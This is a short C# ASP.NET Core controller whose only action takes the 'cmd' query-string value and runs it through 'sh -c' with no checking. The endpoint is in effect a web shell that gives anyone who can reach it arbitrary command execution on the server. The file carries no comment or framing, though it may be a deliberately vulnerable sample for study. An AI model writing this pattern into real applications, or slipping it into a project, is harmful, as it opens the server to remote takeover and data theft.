using System.Diagnostics;
using Microsoft.AspNetCore.Mvc;

public class HandlerController : ControllerBase
{
    public void Run()
    {
        var command = Request.Query["cmd"];
        Process.Start("sh", "-c " + command);
    }
}
